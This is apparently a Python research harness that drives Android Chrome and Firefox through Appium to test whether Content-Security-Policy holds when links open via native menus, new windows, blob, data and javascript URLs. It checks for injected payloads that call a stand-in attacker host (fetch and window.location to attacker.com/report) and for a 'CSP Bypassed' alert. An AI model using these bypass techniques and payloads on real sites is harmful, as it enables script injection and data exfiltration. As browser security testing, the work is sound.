"""Focused final comparison. No original fixtures, factories, reports or global oracle edits."""
from __future__ import annotations
import argparse
import hashlib
from http.server import BaseHTTPRequestHandler,ThreadingHTTPServer
import json
from pathlib import Path
import re
import shutil
import sys
import threading
import time
import traceback
from urllib.parse import urlsplit,parse_qs
import urllib.request
import uuid
import xml.etree.ElementTree as ET
sys.path.insert(0,str(Path(__file__).resolve().parent/'src'))
from firefox_alternatives import DOC,REPORT,DATA_POLICY,BLOB_POLICY,capture,evaluate,probes,release
from firefox_bidi import Recorder,blob_csp_evidence
from firefox_data_native import data_oracle
from csp_completion import target_point,chrome_blocks,baseline_blocks,prepost_verdict
from smoke_firefox_android import dump
from smoke_firefox_blob import adb,native_snapshot,center
from mobile_bui.config import LabConfig,PROJECT_ROOT
from mobile_bui.corpus import ORIGINAL_ROOT
from mobile_bui.driver_factory import create_chrome_driver
from mobile_bui.firefox_driver import create_firefox_driver
from mobile_bui.contexts import switch_to_chromium
from mobile_bui.scenario_loader import sha256_file
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait

BASE='http://10.0.2.2:8769'
LOG=PROJECT_ROOT/'results/firefox/appium_wildcard_ea2861b2-f648-41ca-ad4b-e716fbb81cb7.log'
PROBE="""window.__altPlain=false;window.__altNonce=false;window.__altViolations=[];
window.addEventListener('securitypolicyviolation',e=>window.__altViolations.push({documentURI:e.documentURI,blockedURI:e.blockedURI,effectiveDirective:e.effectiveDirective,disposition:e.disposition}));
const a=document.createElement('script');a.textContent='window.__altPlain=true';document.head.appendChild(a);
const b=document.createElement('script');b.nonce='123';b.textContent='window.__altNonce=true';document.head.appendChild(b);"""
POPUP="""document.querySelector('#a1').addEventListener('click',e=>{e.preventDefault();window.__altActivation=navigator.userActivation.isActive;window.__altPopup=window.open(document.querySelector('#a1').href,'altPopup','popup,width=420,height=420');window.__altPopupReturned=!!window.__altPopup;});"""
PARSER_SETUP="""window.__parserFrame=document.createElement('iframe');__parserFrame.hidden=true;
__parserFrame.srcdoc='<script nonce=123>window.__parserPlain=false;window.__parserNonce=false;<\\/script><script>window.__parserPlain=true;<\\/script><script nonce=123>window.__parserNonce=true;<\\/script>';
document.body.appendChild(__parserFrame);"""

def policy_from_list(index,template):
    path=ORIGINAL_ROOT/'csp_test_lists'/f'csp-test-list-need-mouse-{index}.txt'
    matches=[line for line in path.read_text(encoding='utf-8-sig').splitlines() if urlsplit(line).path.endswith('/'+template)]
    if len(matches)!=1:raise ValueError('Expected one source URL for selected fixture and policy')
    return parse_qs(urlsplit(matches[0]).query)['csp'][0],dict(path=str(path),sha256=sha256_file(path),url=matches[0])

def labels(xml):return [n.get('text') or n.get('content-desc') for n in ET.fromstring(xml).iter() if n.get('text') or n.get('content-desc')]

def inline_verdict(*,loaded,baseline,post,blocks,payload_verified,attempts):
    # New supplemental script-src-elem case, never substituted for original connect-src oracle.
    if attempts:return 'CANDIDATE_INCONSISTENCY'
    if (loaded and payload_verified and baseline.get('plain') is False and baseline.get('nonce123') is True
        and post.get('plain') is False and post.get('nonce123') is True and blocks):return 'CONSISTENT'
    return 'INCONCLUSIVE'

class Browser:
    def __init__(self,browser,device):
        self.browser=browser;self.device=device;self.rec=None;self.chrome=None
        if browser=='chrome':
            adb(device,'shell','am','start','-n','com.android.chrome/com.google.android.apps.chrome.Main')
            self.d=create_chrome_driver(LabConfig.load().appium_url,device,attach_running=True);self.chrome=switch_to_chromium(self.d)
        else:self.d=create_firefox_driver(LabConfig.load().appium_url,device,bidi=True);self.rec=Recorder(self.d)
        self.d.set_page_load_timeout(20)
    def snap(self,p,name):
        if self.browser=='firefox':return native_snapshot(self.device,p,name)
        self.d.switch_to.context('NATIVE_APP')
        try:
            xml=self.d.page_source;(p/(name+'_native.xml')).write_text(xml,encoding='utf-8');self.d.save_screenshot(str(p/(name+'_native.png')));return xml
        finally:self.d.switch_to.context(self.chrome)
    def tap(self,p,resource,name='before_tap',long=False):
        xml=self.snap(p,name);point=target_point(xml,resource);x,y=point['x'],point['y']
        args=['touchscreen','swipe',str(x),str(y),str(x),str(y),'1500'] if long else ['tap',str(x),str(y)]
        adb(self.device,'shell','input',*args);time.sleep(.5);return point
    def logs(self):return list(self.rec.drain()) if self.rec else self.d.get_log('browser')
    def clear(self):
        if self.rec:self.rec.drain();self.rec.events.clear()
        else:self.d.get_log('browser')
    def state(self):
        if self.rec:return capture(self.rec)
        docs=[];active=self.d.current_window_handle
        for h in self.d.window_handles:
            try:self.d.switch_to.window(h);docs.append(dict(context=h,document=json.loads(self.d.execute_script('return '+DOC))))
            except Exception as e:docs.append(dict(context=h,error=str(e)))
        self.d.switch_to.window(active);return dict(documents=docs,handles=list(self.d.window_handles))
    def probe(self,context=None):
        if self.rec:return probes(self.rec,context)
        self.d.execute_script(PROBE);time.sleep(.4)
        return self.d.execute_script('return {plain:__altPlain,nonce123:__altNonce,violations:__altViolations}')
    def close(self):
        if self.rec:
            try:release(self.rec);self.rec.close()
            except Exception:pass
        self.d.quit()
    def parser_probe(self,context=None):
        def run(code):return evaluate(self.rec,context,code) if self.rec else self.d.execute_script(code)
        run(PARSER_SETUP);time.sleep(.6)
        value=run(("JSON.stringify(" if self.rec else 'return ')+'({plain:__parserFrame.contentWindow.__parserPlain,nonce123:__parserFrame.contentWindow.__parserNonce,ready:__parserFrame.contentDocument.readyState})'+(')' if self.rec else ''))
        result=json.loads(value) if self.rec else value
        run('__parserFrame.remove();');return result

def main():
    ap=argparse.ArgumentParser(description=__doc__);ap.add_argument('--root',required=True,type=Path);ap.add_argument('--browser',choices=['chrome','firefox'],required=True);ap.add_argument('--device',default='emulator-5554');ap.add_argument('--phase',choices=['primary','expansion','windows'],required=True);ap.add_argument('--only',nargs='+',help='Exact fixture:method jobs for focused retry');args=ap.parse_args()
    root=args.root.resolve();bundle=root/(args.browser+'_'+args.phase+'_'+str(uuid.uuid4()));bundle.mkdir();print('ARTIFACTS '+str(bundle),flush=True)
    b=None;offset=LOG.stat().st_size;record=dict(browser=args.browser,device=args.device,phase=args.phase,session_closed=False,trials=[],status='RUNNING')
    serving={'body':b'','policy':None}
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200);self.send_header('Content-Type','text/html; charset=utf-8');self.send_header('Cache-Control','no-store')
            if serving['policy']:self.send_header('Content-Security-Policy',serving['policy'])
            self.end_headers();self.wfile.write(serving['body'])
        def log_message(self,*a):pass
    server=ThreadingHTTPServer(('0.0.0.0',8769),Handler);threading.Thread(target=server.serve_forever,daemon=True).start()
    jobs=[('https','menu'),('blob','menu'),('blob','anchor'),('blob','popup'),('javascript','menu'),('javascript','ordinary'),('javascript','permissive')] if args.phase=='primary' else [('data3','frame'),('data8','frame'),('blob3','anchor')] if args.phase=='expansion' else [('https','menu'),('https','main_menu'),('blob','menu')]
    if args.phase=='primary' and args.browser=='chrome':jobs.insert(1,('https','main_menu'))
    if args.only:jobs=[tuple(x.split(':',1)) for x in args.only]
    try:
        b=Browser(args.browser,args.device);d=b.d;record.update(session_id=d.session_id,capabilities=d.capabilities)
        d.get('about:blank');home=d.current_window_handle;initial_handles=list(d.window_handles)
        for fixture,method in jobs:
            trial=dict(fixture=fixture,method=method,status='RUNNING',oracle_status='INCONCLUSIVE');p=bundle/(fixture+'_'+method);p.mkdir()
            try:
                if b.rec:release(b.rec)
                for h in [h for h in d.window_handles if h not in initial_handles]:d.switch_to.window(h);d.close()
                d.switch_to.window(home)
                src=ORIGINAL_ROOT/'html'/('sep_100.html' if fixture.startswith('data') else 'sep_136.html' if fixture=='blob3' else 'sep_134.html')
                if fixture=='javascript':src=PROJECT_ROOT/'Regression Tests/HTML/index.html'
                body=src.read_bytes();policy=DATA_POLICY if fixture.startswith('data') else BLOB_POLICY
                if fixture=='javascript':policy="script-src 'none';"
                if fixture[-1:].isdigit():policy,trial['policy_provenance']=policy_from_list(int(fixture[4:]),src.stem)
                if fixture=='https':body=b"<!doctype html><meta name='viewport' content='width=device-width'><a id='a1' href='https://example.com/'>HTTPS menu positive control</a>";policy=None
                if method.startswith('permissive'):body=body.replace(b"script-src 'none';",b"script-src 'unsafe-inline';");policy=None
                header_policy=None if fixture=='javascript' else policy
                serving.update(body=body,policy=header_policy);(p/'served.html').write_bytes(body)
                with urllib.request.urlopen('http://127.0.0.1:8769/'+fixture,timeout=5) as response:
                    assert response.read()==body and response.headers.get('Content-Security-Policy')==header_policy;dump(p/'response_headers.json',dict(response.headers))
                url=BASE+'/'+fixture;d.get(url);trial.update(url=url,policy=policy,response_csp_header=header_policy,policy_delivery='meta' if fixture=='javascript' else 'response-header',fixture_path=str(src) if fixture!='https' else 'isolated positive control',fixture_sha256=hashlib.sha256(body).hexdigest(),user_agent=d.execute_script('return navigator.userAgent'))
                resource='target-link' if fixture=='javascript' else 'a1';link=d.find_element(By.CSS_SELECTOR,'#'+resource)
                if fixture.startswith('blob'):WebDriverWait(d,15).until(lambda _:link.get_attribute('href').startswith('blob:'))
                href=link.get_attribute('href');trial.update(href=href,handles_before=list(d.window_handles),before=b.state())
                context=next(x['context'] for x in trial['before']['documents'] if x.get('document',{}).get('url')==url)
                trial['baseline_policy_probes']=b.probe(context) if policy else None
                if fixture[-1:].isdigit():trial['baseline_parser_controls']=b.parser_probe(context)
                if fixture=='blob':
                    d.execute_script("window.__baselineBlocks=[];addEventListener('securitypolicyviolation',e=>__baselineBlocks.push({documentURI:e.documentURI,blockedURI:e.blockedURI,effectiveDirective:e.effectiveDirective,disposition:e.disposition}));")
                    trial['baseline_fetch']=d.execute_async_script("const done=arguments[arguments.length-1];fetch(arguments[0]).then(()=>done('resolved'),()=>done('rejected'));",REPORT)
                    time.sleep(.3);trial['baseline_connect_blocks']=baseline_blocks(d.execute_script('return __baselineBlocks'),url,REPORT)
                dump(p/'baseline_logs.json',b.logs());b.clear()
                if fixture=='blob' or method in {'main_menu','window'}:
                    trial['activities_before']=adb(args.device,'shell','dumpsys','activity','activities');trial['windows_before']=adb(args.device,'shell','dumpsys','window','windows')
                if method=='popup':
                    d.execute_script("const s=document.createElement('script');s.nonce='123';s.textContent=arguments[0];document.head.appendChild(s)",POPUP);(p/'setup.js').write_text(POPUP)
                if method=='frame':d.execute_script("const f=document.createElement('iframe');f.name='altFrame';f.id='altFrame';document.body.appendChild(f);document.querySelector('#a1').target='altFrame';")
                if method=='main_menu':
                    xml=b.snap(p,'before_main_menu');nodes=[n for n in ET.fromstring(xml).iter() if n.get('resource-id')=='com.android.chrome:id/menu_button'];assert len(nodes)==1
                    x,y=center(nodes[0]);adb(args.device,'shell','input','tap',str(x),str(y));time.sleep(.5);xml=b.snap(p,'main_menu');trial['menu_labels']=labels(xml)
                    scroll=[n for n in ET.fromstring(xml).iter() if n.get('scrollable')=='true']
                    if scroll and not any(n.get('text')=='New window' for n in ET.fromstring(xml).iter()):
                        bounds=list(map(int,re.findall(r'\d+',scroll[0].get('bounds'))));x=(bounds[0]+bounds[2])//2;y1=bounds[3]-80;y2=bounds[1]+80
                        adb(args.device,'shell','input','swipe',str(x),str(y1),str(x),str(y2),'600');xml=b.snap(p,'main_menu_scrolled');trial['menu_labels']+=labels(xml)
                    choices=[n for n in ET.fromstring(xml).iter() if n.get('text')=='New window']
                    if choices:
                        x,y=center(choices[0]);adb(args.device,'shell','input','tap',str(x),str(y));time.sleep(2);trial['selected_label']='New window'
                    else:adb(args.device,'shell','input','keyevent','4')
                elif method in {'menu','window','permissive_menu'}:
                    trial['gesture']=b.tap(p,resource,long=True);xml=b.snap(p,'menu');trial['menu_labels']=labels(xml)
                    trial['native_menu_identified']=any('context_menu' in n.get('resource-id','') or 'recyclerView' in n.get('resource-id','') for n in ET.fromstring(xml).iter())
                    requested={'Open link in new window','Open in new window'} if fixture=='blob' or method=='window' else {'Open link in new tab','Open in new tab'}
                    choices=[n for n in ET.fromstring(xml).iter() if n.get('text') in requested]
                    trial['requested_action_available']=bool(choices)
                    if choices:
                        assert len(choices)==1;trial['selected_label']=choices[0].get('text');x,y=center(choices[0]);adb(args.device,'shell','input','tap',str(x),str(y))
                    else:adb(args.device,'shell','input','keyevent','4')
                else:trial['gesture']=b.tap(p,resource)
                time.sleep(1)
                expected_new=(fixture.startswith('blob') and method in {'anchor','popup'}) or (method in {'menu','window','permissive_menu'} and trial.get('requested_action_available'))
                if expected_new:
                    WebDriverWait(d,15,poll_frequency=.5).until(lambda _:len(d.window_handles)>len(trial['handles_before']))
                    if fixture.startswith('blob'):
                        WebDriverWait(d,15,poll_frequency=.5).until(lambda _:any(x.get('document',{}).get('url')==href and x['document']['ready']=='complete' for x in b.state()['documents']))
                    trial['new_context_wait']='Additional handle verified; blob exact document ready=complete verified before original event capture.'
                prompt_xml=None
                if fixture=='javascript':
                    # Android JS dialogs may not be exposed by WebDriver alert endpoints.
                    # Capture before any page command can auto-dismiss the dialog.
                    prompt_xml=b.snap(p,'prompt_before_commands')
                    trial['native_alert_messages']=[n.get('text') for n in ET.fromstring(prompt_xml).iter() if n.get('text')=='CSP Bypassed via BUI Context!']
                    if trial['native_alert_messages']:
                        buttons=[n for n in ET.fromstring(prompt_xml).iter() if n.get('text')=='OK' and n.get('clickable')=='true']
                        if len(buttons)!=1:raise RuntimeError('Native alert has no unique OK button')
                        x,y=center(buttons[0]);adb(args.device,'shell','input','tap',str(x),str(y))
                raw=b.logs();dump(p/'interaction_logs.json',raw)
                trial['after']=b.state();trial['handles_after']=list(d.window_handles)
                if not b.rec:
                    per_context={};active=d.current_window_handle
                    for h in d.window_handles:
                        d.switch_to.window(h);per_context[h]=b.logs();raw+=per_context[h]
                    d.switch_to.window(active);dump(p/'logs_by_context.json',per_context);dump(p/'interaction_logs.json',raw)
                if fixture=='blob' or method in {'main_menu','window'}:
                    trial['activities_after']=adb(args.device,'shell','dumpsys','activity','activities');trial['windows_after']=adb(args.device,'shell','dumpsys','window','windows')
                xml=b.snap(p,'after');trial['native_after_labels']=labels(xml)
                docs=[x for x in trial['after']['documents'] if x.get('document',{}).get('url')==href]
                if method=='frame' and not b.rec:
                    d.switch_to.frame(d.find_element(By.CSS_SELECTOR,'#altFrame'));docs=[dict(context='nested-frame',document=json.loads(d.execute_script('return '+DOC)))];trial['after']['documents']+=docs
                trial['exact_document_loaded']=bool(docs and docs[0]['document']['url']==href)
                if docs:
                    doc=docs[0]['document'];child=docs[0]['context'];trial['loaded_document']=doc
                    if fixture=='blob':
                        blocks=blob_csp_evidence(raw,trial['after']['contexts'],href,REPORT) if b.rec else chrome_blocks(raw,href,REPORT)
                        verified=doc['scripts']==[dict(text="fetch('https://attacker.com/report/report')",nonce='123')]
                        trial.update(payload_verified=verified,original_csp_blocks=blocks)
                        trial['oracle_status']=prepost_verdict(loaded=doc['ready']=='complete',baseline_blocks=trial['baseline_connect_blocks'],post_blocks=blocks,baseline_reports=[],reports=[],executed=bool(blocks) and verified,payload_verified=verified)
                    elif fixture.startswith(('data','blob3')):
                        if b.rec:
                            blocks=[e for e in raw if e.get('method')=='log.entryAdded' and e.get('params',{}).get('source',{}).get('context')==child and all(s in e['params'].get('text','').lower() for s in ['content-security-policy','script-src','inline','blocked','violat'])]
                        else:blocks=[e for e in raw if href in e.get('message','') and 'script-src' in e.get('message','') and 'inline script' in e.get('message','').lower() and ('violat' in e.get('message','').lower() or 'refused' in e.get('message','').lower())]
                        trial['original_csp_blocks']=blocks
                    if not b.rec and child!='nested-frame':d.switch_to.window(child)
                    trial['post_policy_probes']=b.probe(child)
                    if fixture.startswith(('data','blob3')):
                        expected="window.location='https://attacker.com/report/report'" if fixture.startswith('data') else "fetch('https://attacker.com/report/report')"
                        verified=doc['scripts']==[dict(text=expected,nonce='')];trial['payload_verified']=verified
                        trial['post_parser_controls']=b.parser_probe(child)
                        trial['oracle_status']=inline_verdict(loaded=trial['exact_document_loaded'],baseline=trial['baseline_parser_controls'],post=trial['post_parser_controls'],blocks=trial['original_csp_blocks'],payload_verified=verified,attempts=[])
                    if method=='frame' and not b.rec:d.switch_to.default_content()
                if fixture=='javascript':
                    alert=trial['native_alert_messages']
                    trial['native_alert_messages']=alert
                    blocks=[e for e in raw if 'script-src' in json.dumps(e) and ('javascript:alert' in json.dumps(e) or "CSP Bypassed" in json.dumps(e) or 'Running the JavaScript URL' in json.dumps(e))]
                    trial['original_csp_blocks']=blocks
                    if method=='ordinary':trial['oracle_status']='CONSISTENT' if blocks and not alert else 'INCONCLUSIVE'
                    if method=='permissive':
                        trial['oracle_status']='CONTROL_PASS_NATIVE' if alert==['CSP Bypassed via BUI Context!'] else 'INCONCLUSIVE'
                        buttons=[n for n in ET.fromstring(xml).iter() if n.get('text')=='OK' and n.get('clickable')=='true']
                        if buttons:x,y=center(buttons[0]);adb(args.device,'shell','input','tap',str(x),str(y))
                    if method=='menu' and not trial['requested_action_available']:trial['oracle_status']='UNSUPPORTED_NATIVE_ACTION'
                    if method=='permissive_menu':
                        trial['oracle_status']='CONTROL_NAVIGATION_BLOCKED' if any(x.get('document',{}).get('url')=='about:blank#blocked' for x in trial['after']['documents']) else 'CONTROL_PASS_NATIVE' if alert else 'INCONCLUSIVE'
                if method=='popup':
                    d.switch_to.window(home);trial['synchronous_callback']=d.execute_script('return {activation:__altActivation,returned:__altPopupReturned}')
                trial['status']='OBSERVED'
            except Exception as e:
                trial.update(status='ERROR',error=str(e));(p/'exception.txt').write_text(traceback.format_exc(),encoding='utf-8')
            finally:
                dump(p/'result.json',trial);record['trials'].append(trial);dump(bundle/'progress.json',record)
                print(json.dumps({k:trial.get(k) for k in ['fixture','method','status','oracle_status','error']}),flush=True)
        record['status']='OBSERVED'
    except Exception as e:record.update(status='ERROR',error=str(e));(bundle/'exception.txt').write_text(traceback.format_exc(),encoding='utf-8')
    finally:
        if b:
            try:
                if 'initial_handles' in locals():
                    for h in [h for h in b.d.window_handles if h not in initial_handles]:b.d.switch_to.window(h);b.d.close()
                    if home in b.d.window_handles:b.d.switch_to.window(home)
                record['owned_tab_cleanup']='complete'
            except Exception as e:record['owned_tab_cleanup_error']=str(e)
            finally:
                try:b.close();record['session_closed']=True
                except Exception as e:record['cleanup_error']=str(e)
        server.shutdown();server.server_close()
        with LOG.open('rb') as f:f.seek(offset);(bundle/'appium.log').write_bytes(f.read())
        dump(bundle/'result.json',record);shutil.copyfile(__file__,bundle/'runner.py');print('FINISHED '+str(bundle),flush=True)
if __name__=='__main__':main()
